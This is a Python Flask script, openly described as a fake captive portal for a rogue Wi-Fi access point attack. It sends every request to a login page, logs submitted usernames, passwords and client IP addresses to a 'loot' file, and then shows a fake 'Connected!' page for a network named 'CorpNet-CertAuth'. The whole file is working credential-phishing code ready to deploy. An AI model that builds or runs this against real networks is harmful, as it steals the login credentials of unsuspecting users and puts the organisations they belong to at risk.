#!/usr/bin/env python3
"""
Fake captive portal for EAP-TLS rogue AP attack.
Serves a convincing WiFi login page and logs captured credentials.
"""

from flask import Flask, render_template, request, redirect
import os
import datetime

app = Flask(__name__)
LOOT_DIR = os.environ.get("LOOT_DIR", "/opt/loot")
CREDS_FILE = os.path.join(LOOT_DIR, "captive_creds.txt")


@app.route("/", defaults={"path": ""})
@app.route("/<path:path>")
def catch_all(path):
    """Redirect all requests to the login page."""
    return redirect("/login")


@app.route("/login", methods=["GET", "POST"])
def login():
    if request.method == "POST":
        username = request.form.get("username", "")
        password = request.form.get("password", "")
        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")

        # Log captured credentials
        log_entry = f"[{timestamp}] username={username} password={password} ip={request.remote_addr}\n"
        print(f"[CAPTIVE] Captured: {log_entry.strip()}")

        with open(CREDS_FILE, "a") as f:
            f.write(log_entry)

        # Show a "connecting..." page then redirect to a fake success
        return "<html><body style='background:#1a1a2e;color:#eee;text-align:center;padding-top:100px;font-family:sans-serif;'><h2>Authenticating...</h2><p>Please wait while we verify your credentials.</p><script>setTimeout(function(){window.location='/success'},3000);</script></body></html>"

    return render_template("login.html")


@app.route("/success")
def success():
    return "<html><body style='background:#1a1a2e;color:#eee;text-align:center;padding-top:100px;font-family:sans-serif;'><h2>Connected!</h2><p>You are now connected to CorpNet-CertAuth.</p></body></html>"


if __name__ == "__main__":
    os.makedirs(LOOT_DIR, exist_ok=True)
    bind_host = os.environ.get("BIND_HOST", "10.0.4.1")
    app.run(host=bind_host, port=80, debug=False)
